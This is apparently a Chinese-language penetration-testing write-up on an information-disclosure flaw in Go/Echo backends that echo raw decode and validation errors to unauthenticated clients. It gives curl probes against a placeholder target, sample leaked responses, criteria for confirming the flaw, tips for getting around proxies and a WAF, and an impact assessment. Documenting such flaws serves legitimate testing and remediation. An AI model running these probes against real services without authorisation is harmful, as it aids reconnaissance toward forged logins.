# Go/Echo 未认证错误链回显（内部类型名 + 校验字段名）

## 0. 原理 / 适用面

Go + Echo v4（常见 `e.Bind` + `go-playground/validator`）在请求解码/校验失败时，若业务 Handler 把底层 `error.Error()` 原样拼进统一响应信封的 `data` 字段，就会把以下内部信息回显给未认证客户端：

- `internal=json: cannot unmarshal array into Go value of type <包名>.<结构体>` → 内部包名/结构体名
- `expected=<包名>.<类型>, got=array, field=, offset=1` → 解码目标类型
- `Address required; Signature required` → validator 的字段名与校验规则
- `code=415, message=Unsupported Media Type` → Echo 默认 HTTPError 文本
- 内部业务错误码表（未认证可读）

解码发生在鉴权之前，故无需账号/Cookie/Token。单独看是低危信息泄露，价值在于为后续签名登录/请求伪造提供精确字段与类型。

## 1. 前置条件

- 目标为 Go + Echo 后端，响应形如 `{"code":1111,"message":"data_submit_error","data":"..."}`。
- 无需凭据；HTTPS 可达。
- 本机有 HTTP 代理时必须直连（`curl --noproxy '*'`；python `session.trust_env=False` 并清空 proxies），否则可能拿到代理页/假 403。
- Cloudflare 等 CDN 前置不影响（本例即经 Cloudflare）。

## 2. 复现步骤（三发定性 + 一发扩展）

```bash
T=https://<TARGET>

# ① 数组代替对象 → 内部结构体名
curl -sS --noproxy '*' -D - -X POST "$T/user/login" \
  -H 'Content-Type: application/json' --data '[]'

# ② 空对象 → validator 字段名
curl -sS --noproxy '*' -X POST "$T/user/login" \
  -H 'Content-Type: application/json' --data '{}'

# ③ 错误 Content-Type → Echo 默认 415 原文
curl -sS --noproxy '*' -X POST "$T/user/login" \
  -H 'Content-Type: text/plain' --data '{"address":"x"}'
```

实测回显（2026-11-10，未认证）：

```
HTTP/1.1 400
{"code":1111,"message":"data_submit_error","data":"code=400, message=Unmarshal type error: expected=routes.req_type, got=array, field=, offset=1, internal=json: cannot unmarshal array into Go value of type routes.req_type"}

HTTP/1.1 400
{"code":1111,"message":"data_submit_error","data":"Address required; Signature required"}

HTTP/1.1 400
{"code":1111,"message":"data_submit_error","data":"code=415, message=Unsupported Media Type"}
```

④ 错误码表枚举（同一模式可跨路由）：

```bash
curl -sS --noproxy '*' -X POST "$T/user/num_map" \
  -H 'Content-Type: application/json' --data '{}'
# → 400 "Lang required"
curl -sS --noproxy '*' -X POST "$T/user/num_map" \
  -H 'Content-Type: application/json' --data '{"lang":"en"}'
# → 200，未认证返回内部错误码表
```

## 3. 判据

同时满足即成立：

1. HTTP 400（或 415 被业务包成 400）。
2. 响应体的业务 `data`/`message` 字段中出现以下任一：
   - `internal=json: cannot unmarshal`
   - `expected=<pkg>.<Type>, got=`
   - validator 的 `<字段名> required` 文案
   - `code=415, message=Unsupported Media Type`
3. 同一模式在多个路由上重复出现（证明是全局错误处理，不是单点 bug）。
4. 阴性对照：正常合法请求不返回这些内部串。

## 4. 失败时的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 403 / HTML / 代理页 | 本机代理按 Host 分流 | `--noproxy '*'`、清空 http(s)_proxy |
| 400 但 data 是固定错误码/空 | 已改为统一错误码，不拼原文 | 该路线到此为止 |
| 415 被网关改成 400/HTML | WAF 拦了 text/plain | 换 application/x-www-form-urlencoded 或在业务路由上换畸形 JSON |
| 所有路由都 400 同一文案 | 全局鉴权前的前置中间件拦截 | 换未鉴权路由（login/num_map 一类）再试 |
| 回显长度/文案变化 | 版本更新 | 以「出现 Go 包名/internal=/validator 字段名」为判据，别死认字符串 |

## 5. 影响边界

- 只泄露结构，不直接执行命令、不直接越权。
- 可用于：确定请求体字段名 → 精确构造签名登录；确认内部类型 → 寻找绑定差异；读取错误码表 → 判断业务分支。
- severity 定 low；若同一响应还带堆栈/文件路径则升级评估。
